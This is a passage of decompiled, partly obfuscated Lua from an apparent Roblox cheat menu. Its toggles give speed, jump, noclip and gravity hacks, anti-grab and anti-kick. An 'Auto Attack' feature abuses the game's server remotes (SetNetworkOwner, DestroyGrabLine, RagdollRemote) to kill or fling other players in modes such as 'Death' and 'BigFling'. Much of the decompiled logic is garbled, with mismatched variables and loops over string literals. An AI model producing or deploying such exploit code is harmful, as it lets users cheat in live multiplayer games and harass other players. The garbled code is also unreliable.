                if not u then
                    return;
                end;
                
                v2 = u.FindFirstChild(u, "ObjectModel");
                
                if not v2 then
                    return;
                end;
                
                R = v2.GetChildren;
                j = {
                    R(v2)
                };
                v9 = R[2];
                v4 = R[3];
                
                for v4, P in pairs(k("pairs")) do
                    R = v4;
                    
                    if P.IsA(P, "BasePart") then
                        P.CanCollide = r48;
                    end; 
                end;
                
                return; 
            end);
            
            return; 
        end;
        r49 = false;
        r51 = 1;
        rK = MainTab;
        
        rK.CreateSection(rK, "WalkSpeed");
        
        rK = MainTab;
        
        rK.CreateToggle(rK, {
            ["Name"] = "WalkSpeed     <font face=\"GothamBlack\" color=\"rgb(255, 230, 100)\">[SPEED]</font>",
            ["CurrentValue"] = false,
            ["Flag"] = "Player_CustomSpeed",
            ["Callback"] = function(arg1_28, ...)
                h = arg1_28;
                r49 = h;
                
                if r50 then
                    g = r50;
                    
                    g.Disconnect(g);
                end;
                
                if h then
                    e = r25.Heartbeat;
                    
                    r50 = e.Connect(e, function(...)
                        
                        u = r15("\xee\x0e\x0cc\xef\xb2\xa3z+", 6727847119932);
                        d = r26[B[e][u]];
                        e = h and d.FindFirstChild(d, "HumanoidRootPart");
                        v1 = h and d.FindFirstChildOfClass(d, "Humanoid");
                        
                        if e then
                            g = v1 and v1.MoveDirection.Magnitude > 0;
                            d = r26[B[e][u]];
                        end;
                        
                        if e then
                            e.CFrame = e.CFrame + v1.MoveDirection.Unit * r51;
                        end;
                        
                        return; 
                    end);
                end;
                
                return; 
            end
        });
        
        rK = MainTab;
        
        rK.CreateInput(rK, {
            ["Name"] = "WalkSpeed Value",
            ["CurrentValue"] = tostring(r51),
            ["PlaceholderText"] = "Enter speed",
            ["RemoveTextAfterFocusLost"] = false,
            ["Flag"] = "Player_SpeedInput",
            ["Callback"] = function(arg1_29, ...)
                d = tonumber;
                
                e = d(arg1_29);
                
                if e then
                    g = e > 0;
                end;
                
                if e then
                    d = e;
                    r51 = d;
                end;
                
                return; 
            end
        });
        
        r52 = false;
        r54 = 50;
        cK = MainTab;
        
        cK.CreateSection(cK, "JumpPower");
        
        cK = MainTab;
        
        cK.CreateToggle(cK, {
            ["Name"] = "JumpPower    <font face=\"GothamBlack\" color=\"rgb(50, 200, 255)\">[POWER]</font>",
            ["CurrentValue"] = false,
            ["Flag"] = "JumpPowerToggleFlag",
            ["Callback"] = function(arg1_30, ...)
                h = arg1_30;
                r52 = h;
                
                if r53 then
                    g = r53;
                    
                    g.Disconnect(g);
                end;
                
                if h then
                    e = r25.Heartbeat;
                    
                    r53 = e.Connect(e, function(...)
                        
                        u = r15("\x02\x08~A\x10\xc3\x18.\x12", 18193994850584);
                        d = r26[B[e][u]];
                        e = d and d.FindFirstChildOfClass(d, "Humanoid");
                        
                        if e then
                            e.JumpPower = r54;
                            e.UseJumpPower = true;
                        end;
                        
                        return; 
                    end);
                else
                    e = r26.Character;
                    
                    if e then
                        
                        u = e.FindFirstChildOfClass(e, "Humanoid");
                    end;
                    
                    d = h;
                    
                    if e then
                        e.JumpPower = 50;
                        e.UseJumpPower = false;
                    end;
                    
                    return;
                end; 
            end
        });
        
        cK = MainTab;
        
        cK.CreateInput(cK, {
            ["Name"] = "JumpPower Value",
            ["CurrentValue"] = tostring(r54),
            ["PlaceholderText"] = "Enter jump power",
            ["RemoveTextAfterFocusLost"] = false,
            ["Flag"] = "Player_JumpPowerInput",
            ["Callback"] = function(arg1_31, ...)
                d = tonumber;
                
                e = d(arg1_31);
                
                if e then
                    g = e > 0;
                end;
                
                if e then
                    d = e;
                    r54 = d;
                end;
                
                return; 
            end
        });
        
        r55 = false;
        cK = MainTab;
        
        cK.CreateSection(cK, "Infinite Jump");
        
        cK = MainTab;
        
        cK.CreateToggle(cK, {
            ["Name"] = "Infinite Jump    <font face=\"GothamBlack\" color=\"rgb(255, 150, 50)\">[JUMP]</font>",
            ["CurrentValue"] = false,
            ["Flag"] = "Player_InfiniteJump",
            ["Callback"] = function(arg1_32, ...)
                r55 = arg1_32;
                
                return; 
            end
        });
        
        cK = r35.JumpRequest;
        
        cK.Connect(cK, function(...)
            d = r55;
            
            if d then
                d = r26.Character;
                e = d and d.FindFirstChildOfClass(d, "Humanoid");
                
                if e then
                    e.ChangeState(e, Enum.HumanoidStateType.Jumping);
                end;
            end;
            
            return; 
        end);
        
        cK = MainTab;
        
        cK.CreateSection(cK, "Miscellaneous");
        
        cK = MainTab;
        
        cK.CreateToggle(cK, {
            ["Name"] = "Infinite Zoom    <font face='GothamBlack' color='rgb(255, 200, 50)'>[ZOOM]</font>",
            ["CurrentValue"] = false,
            ["Flag"] = "Useful_InfiniteZoom",
            ["Callback"] = function(arg1_33, ...)
                if arg1_33 then
                    r26.CameraMaxZoomDistance = 5000000;
                    r26.CameraMinZoomDistance = 0.5;
                else
                    r26.CameraMaxZoomDistance = 0.5;
                    r26.CameraMinZoomDistance = 0.5;
                end;
                
                camera.FieldOfView = 70;
                
                return; 
            end
        });
        
        cK = MainTab;
        
        cK.CreateToggle(cK, {
            ["Name"] = "Walk on Water    <font face=\"GothamBlack\" color=\"rgb(50, 200, 255)\">[FLOAT]</font>",
            ["CurrentValue"] = false,
            ["Flag"] = "Useful_WalkOnWater",
            ["Callback"] = function(arg1_34, ...)
                ChangeCollision(arg1_34);
                
                return; 
            end
        });
        
        r56 = false;
        cK = MainTab;
        
        cK.CreateToggle(cK, {
            ["Name"] = "Noclip     <font face=\"GothamBlack\" color=\"rgb(255, 100, 100)\">[PHASE]</font>",
            ["CurrentValue"] = false,
            ["Flag"] = "Player_Noclip",
            ["Callback"] = function(arg1_35, ...)
                r56 = arg1_35;
                
                return; 
            end
        });
        
        cK = r25.Stepped;
        
        cK.Connect(cK, function(...)
            if not r56 then
                return;
            end;
            
            h = r26.Character;
            
            if not h then
                return;
            end;
            
            v2 = h.GetDescendants;
            u = {
                v2(h)
            };
            e = v2[2];
            u = v2[1];
            
            for v1, v9 in pairs(k(u)) do
                v2 = v1;
                
                if v9.IsA(v9, "BasePart") then
                    v9.CanCollide = false;
                end; 
            end;
            
            return; 
        end);
        
        cK = MainTab;
        
        cK.CreateSection(cK, "Camera");
        
        r57 = false;
        r58 = 70;
        cK = MainTab;
        
        cK.CreateToggle(cK, {
            ["Name"] = "Custom FOV     <font face=\"GothamBlack\" color=\"rgb(255, 150, 200)\">[FOV]</font>",
            ["CurrentValue"] = false,
            ["Flag"] = "Camera_FOVToggle",
            ["Callback"] = function(arg1_36, ...)
                r57 = arg1_36;
                
                if r57 then
                    camera.FieldOfView = r58;
                else
                    camera.FieldOfView = 70;
                end;
                
                return; 
            end
        });
        
        cK = MainTab;
        
        cK.CreateSlider(cK, {
            ["Name"] = "FOV Value",
            ["Range"] = {
                -120,
                120
            },
            ["Increment"] = 1,
            ["Suffix"] = "\xc2\xb0",
            ["CurrentValue"] = r58,
            ["Flag"] = "Camera_FOVSlider",
            ["Callback"] = function(arg1_37, ...)
                r58 = arg1_37;
                
                if r57 then
                    camera.FieldOfView = r58;
                end;
                
                return; 
            end
        });
        
        cK = MainTab;
        
        cK.CreateSection(cK, "Gravity");
        
        r59 = false;
        r60 = 196.2;
        r61 = 100;
        cK = MainTab;
        
        cK.CreateToggle(cK, {
            ["Name"] = "Custom Gravity     <font face=\"GothamBlack\" color=\"rgb(89,200,104)\">[GRAVITY]</font>",
            ["CurrentValue"] = false,
            ["Flag"] = "GravityToggle",
            ["Callback"] = function(arg1_38, ...)
                r59 = arg1_38;
                
                if r59 then
                    workspace.Gravity = r60;
                else
                    workspace.Gravity = r61;
                end;
                
                return; 
            end
        });
        
        cK = MainTab;
        
        cK.CreateSlider(cK, {
            ["Name"] = "Gravity Value",
            ["Range"] = {
                0,
                1000
            },
            ["Increment"] = 1,
            ["Suffix"] = " gravity",
            ["CurrentValue"] = 100,
            ["Flag"] = "GravitySlider",
            ["Callback"] = function(arg1_39, ...)
                r60 = arg1_39;
                
                if r59 then
                    workspace.Gravity = r60;
                end;
                
                return; 
            end
        });
        
        cK = invTab;
        
        cK.CreateSection(cK, "Anti Grab");
        
        cK = invTab;
        
        cK.CreateButton(cK, {
            ["Name"] = "anti gucci     <font face=\"GothamBlack\" color=\"rgb(255,251,0)\">BLOBMAN</font>   <font face=\"GothamBlack\" color=\"rgb(255,0,0)\">OP</font>   <font face=\"GothamBlack\" color=\"rgb(39,245,218)\">PREMIUM</font>",
            ["Callback"] = function(...)
                h = r26.Character;
                
                if h then
                    r38 = h;
                    d = r38;
                    
                    humanoid = d.WaitForChild(d, "Humanoid");
                    d = r38;
                    humanoidRootPart = d.WaitForChild(d, "HumanoidRootPart");
                    r62 = humanoidRootPart.Position;
                    d = SpawnToyRF;
                    
                    d.InvokeServer(d, "CreatureBlobman", CFrame.new(0, 50000, 0), Vector3.new(0, 60, 0));
                    
                    d = Workspace;
                    u = d.WaitForChild(d, r26.Name .. "SpawnedInToys", 5);
                    
                    if u then
                        
                        v2 = u.FindFirstChild(u, "CreatureBlobman");
                        
                        if v2 then
                            
                            v9 = v2.FindFirstChild(v2, "Head");
                            
                            if v9 then
                                v9.Anchored = true;
                                
                                v9.CFrame = CFrame.new(0, 50000, 0);
                            end;
                            
                            v4 = v2.FindFirstChild(v2, "VehicleSeat");
                            
                            if v4 then
                                
                                j = v4.IsA(v4, "VehicleSeat");
                            end;
                            
                            if v4 then
                                task.wait(0.5);
                                
                                humanoidRootPart.CFrame = v4.CFrame + Vector3.new(0, 2, 0);
                                
                                task.wait(.2);
                                v4.Sit(v4, humanoid);
                            end;
                        end;
                    end;
                    
                    if nil then
                        nil.Disconnect(nil);
                    end;
                    
                    d = r25.Heartbeat;
                    d = humanoid;
                    
                    v2 = d.Connect(d, function(...)
                        if not humanoid or not humanoidRootPart then
                            return;
                        end;
                        
                        pcall(function(...)
                            d = RagdollRemote;
                            h = humanoidRootPart;
                            
                            d.FireServer(d, h, 0);
                            
                            return; 
                        end);
                        
                        return; 
                    end);
                    v4 = d.GetPropertyChangedSignal(d, "Jump");
                    
                    v4.Connect(v4, function(...)
                        j = 24145147882475;
                        
                        if humanoid[r16[r15("$\x88q\xd1", j)]] and humanoid.Sit then
                            r62 = humanoidRootPart.Position;
                        end;
                        
                        return; 
                    end);
                    task.spawn(function(...)
                        while humanoid.Sit do
                            task.wait(1); 
                        end;
                        
                        j = 7220696337698;
                        
                        task.wait(0.5);
                        
                        humanoidRootPart.CFrame = CFrame[r16[r15("\xcc$\xf7", j)]](r62);
                        
                        return; 
                    end);
                    
                    return;
                else
                    h = r26.CharacterAdded;
                    
                    g = h.Wait(h);
                end; 
            end
        });
        
        cK = invTab;
        
        cK.CreateButton(cK, {
            ["Name"] = "Invisibility / train Gucci  <font face=\"GothamBlack\" color=\"rgb(255,0,0)\">OP</font>   <font face=\"GothamBlack\" color=\"rgb(39,245,218)\">PREMIUM</font>",
            ["Callback"] = function(...)
                d = game;
                d = game;
                
                d.GetService(d, "RunService");
                
                d = game;
                
                d.GetService(d, "Workspace");
                
                u = d.GetService(d, "Players").LocalPlayer;
                v2 = u.Character;
                g = v2;
                
                if v2 then
                    
                    r63 = v2.WaitForChild(v2, "Humanoid");
                    r64 = v2.WaitForChild(v2, "HumanoidRootPart");
                    d = d.GetService(d, "Workspace").Map.AlwaysHereTweenedObjects.Train.Object.ObjectModel;
                    j = d.WaitForChild(d, "Seat");
                    r65 = r64.Position;
                    
                    task.wait(0.5);
                    
                    r64.CFrame = j.CFrame + Vector3.new(0, 2, 0);
                    
                    task.wait(.2);
                    j.Sit(j, r63);
                    
                    if nil then
                        nil.Disconnect(nil);
                    end;
                    
                    d = d.GetService(d, "RunService").Heartbeat;
                    
                    P = d.Connect(d, function(...)
                        if not r63 or not r64 then
                            return;
                        end;
                        
                        pcall(function(...)
                            d = RagdollRemote;
                            h = B[v4];
                            
                            d.FireServer(d, h, 0);
                            
                            return; 
                        end);
                        
                        return; 
                    end);
                    d = r63;
                    H = d.GetPropertyChangedSignal(d, "Jump");
                    
                    H.Connect(H, function(...)
                        if r63.Jump and r63.Sit then
                            r65 = r64.Position;
                        end;
                        
                        return; 
                    end);
                    task.spawn(function(...)
                        while r63.Sit do
                            task.wait(1); 
                        end;
                        
                        task.wait(0.5);
                        r64.CFrame = CFrame.new(r65);
                        
                        return; 
                    end);
                    
                    return;
                else
                    v2 = u.CharacterAdded;
                    
                    g = v2.Wait(v2);
                end; 
            end
        });
        
        r67 = false;
        cK = invTab;
        
        cK.CreateToggle(cK, {
            ["Name"] = "Anti Grab\t   <font face=\"GothamBlack\" color=\"rgb(7,255,0)\">RAGDOLL</font>",
            ["CurrentValue"] = false,
            ["Flag"] = "AntiGrab",
            ["Callback"] = function(arg1_40, ...)
                h = arg1_40;
                r67 = h;
                
                if r66 then
                    g = r66;
                    
                    g.Disconnect(g);
                end;
                
                if not h then
                    return;
                end;
                
                local function r68(arg1_41, ...)
                    r69 = arg1_41;
                    v1 = r16;
                    d = r25.Heartbeat;
                    
                    r66 = d.Connect(d, function(...)
                        if not r67 then
                            return;
                        end;
                        
                        if not r69 then
                            return;
                        end;
                        
                        d = r69;
                        e = r16;
                        
                        h = d.FindFirstChild(d, "Head");
                        d = r69;
                        r70 = d.FindFirstChild(d, "HumanoidRootPart");
                        d = r69;
                        r71 = d.FindFirstChildOfClass(d, "Humanoid");
                        
                        if not h or (not r70 or not r71) then
                            return;
                        end;
                        
                        if not h.FindFirstChild(h, "PartOwner") then
                            return;
                        end;
                        
                        for T = 1, 3 do
                            P = v9;
                            
                            pcall(function(...)
                                d = Struggle;
                                
                                d.FireServer(d);
                                
                                return; 
                            end);
                            pcall(function(...)
                                d = RagdollRemote;
                                
                                d.FireServer(d, r70, 0);
                                
                                return; 
                            end);
                            pcall(function(...)
                                d = DestroyGrabLine;
                                
                                if d then
                                    d = DestroyGrabLine;
                                    
                                    d.FireServer(d);
                                end;
                                
                                return; 
                            end);
                            
                            r71.Sit = false;
                            r71.PlatformStand = false;
                            
                            H = r71;
                            
                            X = H.FindFirstChild(H, "Ragdolled");
                            g = X;
                            
                            if X then
                                H = "task";
                                
                                if H then
                                    
                                    g = H.IsA(H, "BoolValue");
                                end;
                                
                                if H then
                                    H.Value = false;
                                end;
                                
                                r70.AssemblyLinearVelocity = Vector3.zero;
                                r70.AssemblyAngularVelocity = Vector3.zero;
                                
                                pcall(function(...)
                                    d = StopAllVelocity;
                                    
                                    if d then
                                        d = StopAllVelocity;
                                        
                                        d.FireServer(d);
                                    end;
                                    
                                    return; 
                                end);
                                
                                X = d;
                                
                                r70.CFrame = X;
                                
                                pcall(function(...)
                                    d = Look;
                                    
                                    if d then
                                        d = Look;
                                        
                                        v9 = r15("\xe0\xfd5\x8c#(", 26570125799508);
                                        
                                        d.FireServer(d, r70[r16[v9]]);
                                    end;
                                    
                                    return; 
                                end);
                                pcall(function(...)
                                    d = r71;
                                    v9 = r15;
                                    
                                    d.ChangeState(d, Enum.HumanoidStateType.GettingUp);
                                    
                                    return; 
                                end);
                                
                                task.wait();
                            end; 
                        end;
                        
                        pcall(function(...)
                            d = r71;
                            v9 = r15;
                            
                            d.ChangeState(d, Enum.HumanoidStateType.Running);
                            
                            return; 
                        end);
                        
                        return; 
                    end);
                    
                    return; 
                end;
                
                if r26.Character then
                    r68(r26.Character);
                end;
                
                v1 = r26.CharacterAdded;
                
                v1.Connect(v1, function(arg1_42, ...)
                    if B[ma] then
                        r68(arg1_42);
                    end;
                    
                    return; 
                end);
                
                return; 
            end
        });
        
        isAutoAttack = false;
        killMode = "Death";
        isnetworkowner = false;
        Oa = invTab;
        
        Oa.CreateToggle(Oa, {
            ["Name"] = "Auto Attack\t  <font face=\"GothamBlack\" color=\"rgb(255,140,0)\">DEFENSIVE</font>",
            ["CurrentValue"] = false,
            ["Callback"] = function(arg1_43, ...)
                h = arg1_43;
                isAutoAttack = h;
                
                if not h then
                    return;
                end;
                
                task.spawn(function(...)
                    h = false;
                    
                    while isAutoAttack do
                        d = not r67;
                        
                        if d then
                            if not false then
                                d = r34;
                                v1 = "Title";
                                
                                d.Notify(d, {
                                    [v1] = "Error",
                                    ["Content"] = "Enable AntiGrab Before",
                                    ["Image"] = "x",
                                    ["Duration"] = 3
                                });
                                
                                h = true;
                            end;
                            
                            v1 = "task";
                            
                            Env[v1].wait(0.5);
                        end;
                        
                        h = false;
                        v1 = game.Players.LocalPlayer.Character;
                        
                        if v1 then
                            
                            u = v1.FindFirstChild(v1, "Head");
                        end;
                        
                        d = d;
                        
                        if v1 then
                            u = v1.Head;
                            
                            v2 = u.FindFirstChild(u, "PartOwner");
                            
                            if v2 then
                                
                                u = v2.IsA(v2, "StringValue");
                            end;
                            
                            d = v2;
                            
                            if v2 then
                                u = game.Players;
                                
                                v9 = u.FindFirstChild(u, v2.Value);
                                
                                if v9 then
                                    u = v9.Character;
                                end;
                                
                                d = v9;
                                
                                if v9 then
                                    u = v9.Character;
                                    
                                    r72 = u.FindFirstChild(u, "HumanoidRootPart");
                                    v4 = v9.Character;
                                    r73 = v4.FindFirstChild(v4, "Humanoid");
                                    
                                    if r72 then
                                        pcall(function(...)
                                            v1 = 1;
                                            
                                            for h = 1, 10, v1 do
                                                v2 = h;
                                                P = r15;
                                                d = game.ReplicatedStorage.GrabEvents.SetNetworkOwner;
                                                
                                                d.FireServer(d, r72, r72.CFrame);
                                                task.wait(); 
                                            end;
                                            
                                            e = r72;
                                            isnetworkowner = not e.IsGrounded(e) and r72.ReceiveAge == 0;
                                            
                                            if not isnetworkowner then
                                                return;
                                            end;
                                            
                                            e = "Death";
                                            
                                            if killMode == e then
                                                d = game.ReplicatedStorage.GrabEvents.DestroyGrabLine;
                                                
                                                d.FireServer(d, r72);
                                                r72.CFrame = CFrame.new(0, 90000000, 0);
                                                h = Instance.new("BodyVelocity");
                                                h.Velocity = Vector3.new(0, 9000000000, 0);
                                                
                                                P = "\xc0\x80\x9f\x9a";
                                                h.MaxForce = Vector3.new(math[r16[r15(P, 6317822430077)]], math.huge, math.huge);
                                                h.Parent = r72;
                                                
                                                d = r73;
                                                
                                                if d then
                                                    d = r73;
                                                    
                                                    d.ChangeState(d, Enum.HumanoidStateType.Dead);
                                                end;
                                                
                                                d = game;
                                                
                                                e = d.GetService(d, "Debris");
                                                
                                                e.AddItem(e, h, 2);
                                            else
                                                e = "Sky";
                                                
                                                if killMode == e then
                                                    d = game.ReplicatedStorage.GrabEvents.DestroyGrabLine;
                                                    
                                                    d.FireServer(d, r72);
                                                    
                                                    P = "\xff\x8c\x1f\x02\x19\xeb";
                                                    r72.CFrame = CFrame.new(0, 999999, 0);
                                                    h = Instance.new("BodyVelocity");
                                                    h.Velocity = Vector3.new(math[r16[r15(P, 11815433327997)]](-3000, 3000), 9000000000, math.random(-3000, 3000));
                                                    h.MaxForce = Vector3.new(math.huge, math.huge, math.huge);
                                                    h.Parent = r72;
                                                    
                                                    d = game;
                                                    e = d.GetService(d, "Debris");
                                                    
                                                    e.AddItem(e, h, 3);
                                                else
                                                    if killMode == "TpToSpawn" then
                                                        
                                                        r72.CFrame = CFrame.new(0, 0, 0);
                                                    else
                                                        v1 = r16;
                                                        
                                                        if killMode == "BigFling" then
                                                            P = "I\xa4\x89\x05";
                                                            
                                                            r72.CFrame = CFrame.new(0, 100, 0);
                                                            h = Instance.new("BodyVelocity");
                                                            h.MaxForce = Vector3.new(math[r16[r15(P, 8257859227397)]], math.huge, math.huge);
                                                            h.Velocity = Vector3.new(math.random(-1000, 1000), 500, math.random(-1000, 1000));
                                                            h.Parent = r72;
                                                            e = Instance.new("BodyAngularVelocity");
                                                            e.AngularVelocity = Vector3.new(math.random(-500, 500), math.random(-500, 500), math.random(-500, 500));
                                                            e.MaxTorque = Vector3.new(math.huge, math.huge, math.huge);
                                                            e.Parent = r72;
                                                            
                                                            d = game;
                                                            v1 = d.GetService(d, "Debris");
                                                            
                                                            v1.AddItem(v1, h, 5);
                                                            
                                                            d = game;
                                                            v1 = d.GetService(d, "Debris");
                                                            
                                                            v1.AddItem(v1, e, 5);
                                                        else
                                                            if killMode == "Crazy" then
                                                                P = 26578485801048;
                                                                r74 = {
                                                                    Vector3.new(-17, 421, 50),
                                                                    Vector3.new(145, 397, -126),
                                                                    Vector3[r16[r15("Y\xc3\xf1", P)]](157, 254, 89),
                                                                    Vector3.new(-26, 207, -26),
                                                                    Vector3.new(-23, 456, -19),
                                                                    Vector3.new(15, 211, 45)
                                                                };
                                                                
                                                                task.spawn(function(...)
                                                                    h = isAutoAttack;
                                                                    g = r67;
                                                                    
                                                                    while not h do
                                                                        if g then
                                                                            v1 = "IsGrounded";
                                                                            e = r72;
                                                                            isnetworkowner = not e[v1](e) and r72.ReceiveAge == 0;
                                                                            
                                                                            if not isnetworkowner then
                                                                                break;
                                                                            else
                                                                                h = v2[1];
                                                                                e = v2[2];
                                                                                
                                                                                for v1, v2 in ipairs(r74) do
                                                                                    u = v1;
                                                                                    
                                                                                    if not r67 then
                                                                                        
                                                                                    else
                                                                                        j = r72;
                                                                                        isnetworkowner = not j.IsGrounded(j) and r72.ReceiveAge == 0;
                                                                                        
                                                                                        if not isnetworkowner then
                                                                                            
                                                                                        else
                                                                                            
                                                                                            r72.CFrame = CFrame.new(v2);
                                                                                            
                                                                                            task.wait(.04);
                                                                                        end;
                                                                                    end; 
                                                                                end;
                                                                            end;
                                                                        end;
                                                                        
                                                                        return; 
                                                                    end;
                                                                    
                                                                    g = r67; 
                                                                end);
                                                            end;
                                                            
                                                            return;
                                                        end;
                                                    end;
                                                end;
                                            end; 
                                        end);
                                    end;
                                end;
                            end;
                        end;
                        
                        task.wait(.1); 
                    end;
                    
                    return; 
                end);
                
                return; 
            end
        });
        
        Oa = invTab;
        
        Oa.CreateDropdown(Oa, {
            ["Name"] = "Mode    <font face=\"GothamBlack\" color=\"rgb(8,100,34)\">STATE</font>",
            ["Options"] = {
                "Death",
                "Sky",
                "TpToSpawn",
                "BigFling",
                "Crazy"
            },
            ["CurrentOption"] = {
                "Death"
            },
            ["Callback"] = function(arg1_44, ...)
                killMode = arg1_44[1];
                
                return; 
            end
        });
        
        Oa = invTab;
        
        Oa.CreateSection(Oa, "Anti Utility");
        
        Oa = invTab;
        
        Oa.CreateToggle(Oa, {
            ["Name"] = "Anti-Kick     <font face=\"GothamBlack\" color=\"rgb(150,150,150)\">KUNAI</font>",
            ["CurrentValue"] = false,
            ["Callback"] = function(arg1_45, ...)
                if r75 then
                    d = r75;
                    
                    d.Disconnect(d);
                end;
                
                if arg1_45 then
                    task.spawn(function(...)
                        v1 = "Character";
                        h = r26[v1];
                        h = h and h.FindFirstChild(h, "HumanoidRootPart");
                        
                        if h then
                            d = SpawnToyRF;
                            
                            d.InvokeServer(d, "NinjaKunai", h.CFrame * CFrame.new(0, 0, 15), Vector3.new(0, 90, 0));
                        end;
                        
                        return; 
                    end);
                    
                    g = r25.Heartbeat;
                    r75 = g.Connect(g, function(...)
                        v1 = "Character";
                        h = r26[v1];
                        
                        if h then
                            h = r26.Character;
                            
                            g = h.FindFirstChild(h, "HumanoidRootPart");
                        end;
                        
                        r76 = h;
                        
                        if not r76 then
                            return;
                        end;
                        
                        e = {};
                        d = workspace;
                        
                        v1 = d.FindFirstChild(d, r26.Name .. "SpawnedInToys");
                        
                        if v1 then
                            table.insert(e, v1);
                        end;
                        
                        d = workspace;
                        
                        u = d.FindFirstChild(d, "PlotItems");
                        
                        if u then
                            for J = 1, 5 do
                                if u.FindFirstChild(u, "Plot" .. v2) then
                                    table.insert(e, u["Plot" .. v2]);
                                end; 
                            end;
                        end;
                        
                        v2 = false;
                        
                        for v4, P in ("&\xc0h\xd6\x9bJ'\xeb\x86")[1], ipairs(e) do
                            R = v4;
                            v12 = "\x1bz\xfb\xb3\x8a\xb4\x16Q&\x05";
                            
                            v15 = r15(v12, 17737594167363);
                            
                            r77 = P.FindFirstChild(P, r16[v15]);
                            
                            if r77 then
                                v15 = r77;
                                v2 = true;
                                N = true;
                                
                                v12 = v15.FindFirstChild(v15, "StickyPart");
                                X = v12;
                                
                                if v12 then
                                end;
                            end; 
                        end; 
                    end);
                end;
                
                return; 
            end
        });
        
        Oa = invTab;
        
        Oa.CreateSection(Oa, "Anti Defense");
        
        local function r80(arg1_46, ...)
            r81 = arg1_46;
            d = r81;
            
            g = d.WaitForChild(d, "Humanoid");
            r82 = g.FindFirstChild(g, "Ragdolled");
            
            if r82 then
                d = r82;
                
                g = d.GetPropertyChangedSignal(d, "Value");
                v1 = g.Connect(g, function(...)
                    
                    u = r15("\xa6\xf1\xfa\xdb\xbe", 6121418574626);
                    
                    if r82[r16[u]] then
                        v1 = r81;
                        v1 = "ipairs";
                        
                        for e, v2 in ipairs(v1.GetChildren(v1)) do
                            u = e;
                            
                            if v2.IsA(v2, "BasePart") then
                                v2.Anchored = true;
                            end; 
                        end;
                    else
                        u = r81;
                        v2 = {
                            u.GetChildren(u)
                        };
                        v1 = u[3];
                        
                        for v1, v2 in u[1], ipairs(k(v2)) do
                            u = v1;
                            
                            if v2.IsA(v2, "BasePart") then
                                v2.Anchored = false;
                            end; 
                        end;
                        
                        return;
                    end; 
                end);
                r78 = v1;
            end;
            
            return; 
        end;
        
        ya = invTab;
        
        r83 = ya.CreateToggle(ya, {
            ["Name"] = "Anti-Explosion\t  <font face=\"GothamBlack\" color=\"rgb(255,0,0)\">DEFUSE</font>",
            ["CurrentValue"] = false,
            ["Flag"] = "AntiExplosion",
            ["Callback"] = function(arg1_47, ...)
                d = game.Players.LocalPlayer;
                
                if arg1_47 then
                    if d.Character then
                        r80(d.Character);
                    end;
                    
                    d = d.CharacterAdded;
                    
                    r79 = d.Connect(d, function(arg1_48, ...)
                        d = r78;
                        
                        if d then
                            d = r78;
                            
                            d.Disconnect(d);
                        end;
                        
                        r80(arg1_48);
                        
                        return; 
                    end);
                else
                    if r78 then
                        d = r78;
                        
                        d.Disconnect(d);
                    end;
                    
                    if r79 then
                        v1 = r79;
                        
                        v1.Disconnect(v1);
                    end;
                    
                    if e.Character then
                        j = e.Character;
                        v4 = j[3];
                        v9 = j[2];
                        
                        for v4, j in ipairs(j.GetChildren(j)) do
                            u = v4;
                            
                            if j.IsA(j, "BasePart") then
                                j.Anchored = false;
                            end; 
                        end;
                    end;
                    
                    return;
                end; 
            end
        });
        r84 = false;
        r85 = {};
        ea = invTab;
        
        ea.CreateToggle(ea, {
            ["Name"] = "Anti Poison   <font face=\"GothamBlack\" color=\"rgb(100, 200, 255)\">PROTECT</font>",
            ["CurrentValue"] = false,
            ["Flag"] = "AntiPoison",
            ["Callback"] = function(arg1_49, ...)
                h = arg1_49;
                r84 = h;
                
                if h then
                    r85 = {};
                    v9 = workspace;
                    v2 = v9[3];
                    
                    for v2, v9 in v9[1], ipairs(v9.GetDescendants(v9)) do
                        e = v2;
                        d = h;
                        
                        if v9.IsA(v9, "BasePart") and v9.Name == "PoisonHurtPart" then
                            r85[v9] = v9.CFrame;
                            
                            v9.CFrame = v9.CFrame + Vector3.new(0, 10000, 0);
                        end; 
                    end;
                else
                    v9 = r85;
                    v2 = v4[3];
                    
                    for v2, v9 in v4[1], pairs(v9) do
                        if v2 then
                            v4 = v2.Parent;
                        end;
                        
                        d = h;
                        
                        if v2 then
                            v2.CFrame = v9;
                        end; 
                    end;
                    
                    r85 = {};
                    
                    return;
                end; 
            end
        });
        
        r86 = workspace.Map.FactoryIsland.PoisonContainer.ExtinguishPart;
        r87 = r86.Position;
        vm45 = invTab;
        
        vm45.CreateToggle(vm45, {
            ["Name"] = "Anti Burn    <font face=\"GothamBlack\" color=\"rgb(255, 165, 0)\">FIRE</font>",
            ["CurrentValue"] = false,
            ["Flag"] = "AntiBurnToggle",
            ["Callback"] = function(arg1_50, ...)
                if arg1_50 then
                    r86.Transparency = 1;
                    
                    local function e(arg1_51, ...)
                        r90 = arg1_51;
                        d = r90;
                        d = r90;
                        
                        e = d.WaitForChild(d, "Humanoid");
                        r91 = d.WaitForChild(d, "HumanoidRootPart");
                        r92 = e.WaitForChild(e, "FireDebounce", 5);
                        d = r88;
                        
                        if d then
                            d = r88;
                            
                            d.Disconnect(d);
                        end;
                        
                        d = r25.Heartbeat;
                        
                        r88 = d.Connect(d, function(...)
                            g = r90;
                            d = not g.IsDescendantOf(g, workspace);
                            
                            if d then
                                d = r88;
                                
                                d.Disconnect(d);
                                
                                return;
                            end;
                            
                            e = r92;
                            
                            if e then
                                v2 = r16;
                                g = r92.Value;
                            end;
                            
                            d = d;
                            
                            if e then
                                
                                v2 = r15("\x1b<y\x12\t\xcb\xeb\xd6", 31049244145786);
                                v1 = d;
                                v9 = tick() * 3 % 3 < 1;
                                
                                if v9 then
                                    u = r91[r16[v2]];
                                end;
                                
                                d = d;
                                g = v9;
                                
                                if v9 then
                                end;
                            else
                                v2 = "J!L\x9cs\xd4&\xa1";
                                e = r86.Position;
                                
                                r86[r16[r15(v2, 32069707184725)]] = e.Lerp(e, r87, .1);
                            end; 
                        end);
                        
                        return; 
                    end;
                    
                    d = r89;
                    
                    if d then
                        d = r89;
                        
                        d.Disconnect(d);
                    end;
                    
                    d = r26.CharacterAdded;
                    
                    r89 = d.Connect(d, e);
                    
                    if r26.Character then
                        e(r26.Character);
                    end;
                else
                    if r88 then
                        d = r88;
                        
                        d.Disconnect(d);
                    end;
                    
                    if r89 then
                        e = r89;
                        
                        e.Disconnect(e);
                    end;
                    
                    r86.Position = r87;
                    r86.Transparency = 0;
                    
                    return;
                end; 
            end
        });
        
        r95 = false;
        vm45 = invTab;
        
        vm45.CreateToggle(vm45, {
            ["Name"] = "Anti Banana    <font face='GothamBlack' color='rgb(255, 230, 100)'>REMOVE-LEGS</font>",
            ["CurrentValue"] = false,
